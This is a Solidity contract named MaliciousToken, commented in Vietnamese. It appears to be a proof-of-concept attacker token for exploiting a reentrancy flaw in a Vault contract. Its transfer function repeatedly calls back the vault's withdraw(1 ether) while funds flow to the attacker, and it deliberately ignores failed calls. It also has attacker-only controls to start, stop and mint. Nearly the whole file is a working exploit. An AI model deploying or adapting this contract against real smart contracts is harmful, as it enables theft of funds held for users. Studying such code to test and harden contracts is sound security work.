// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/**
 * @title MaliciousToken
 * @notice Token độc hại được thiết kế để khai thác Reentrancy vulnerability trong Vault
 * @dev Token này sẽ gọi lại withdraw() trong quá trình transfer, tạo ra reentrancy attack
 */
contract MaliciousToken {
    string public name = "Malicious Token";
    string public symbol = "MAL";
    uint8 public decimals = 18;
    uint256 public totalSupply;
    
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    
    address public attacker;
    address public targetVault;
    bool public attacking;
    uint256 public attackCount;
    uint256 public maxAttacks = 3; // Số lần tấn công tối đa để tránh gas limit
    
    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);
    
    constructor(uint256 _initialSupply) {
        totalSupply = _initialSupply;
        balanceOf[msg.sender] = _initialSupply;
        attacker = msg.sender;
    }
    
    function setAttackParams(address _vault, uint256 _maxAttacks) external {
        require(msg.sender == attacker, "Not attacker");
        targetVault = _vault;
        maxAttacks = _maxAttacks;
    }
    
    function startAttack() external {
        require(msg.sender == attacker, "Not attacker");
        attacking = true;
        attackCount = 0;
    }
    
    function stopAttack() external {
        require(msg.sender == attacker, "Not attacker");
        attacking = false;
        attackCount = 0;
    }
    
    function transfer(address to, uint256 amount) external returns (bool) {
        return _transfer(msg.sender, to, amount);
    }
    
    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(allowance[from][msg.sender] >= amount, "Insufficient allowance");
        allowance[from][msg.sender] -= amount;
        return _transfer(from, to, amount);
    }
    
    function _transfer(address from, address to, uint256 amount) internal returns (bool) {
        require(balanceOf[from] >= amount, "Insufficient balance");
        
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        
        emit Transfer(from, to, amount);
        
        // REENTRANCY ATTACK: Nếu đang attack và transfer từ vault về attacker
        if (attacking && from == targetVault && to == attacker && attackCount < maxAttacks) {
            attackCount++;
            // Gọi lại withdraw() để rút thêm tiền
            (bool success,) = targetVault.call(
                abi.encodeWithSignature("withdraw(uint256)", 1 ether)
            );
            // Không revert nếu fail để tiếp tục attack
            success; // silence warning
        }
        
        return true;
    }
    
    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }
    
    function mint(address to, uint256 amount) external {
        require(msg.sender == attacker, "Not attacker");
        totalSupply += amount;
        balanceOf[to] += amount;
        emit Transfer(address(0), to, amount);
    }
}
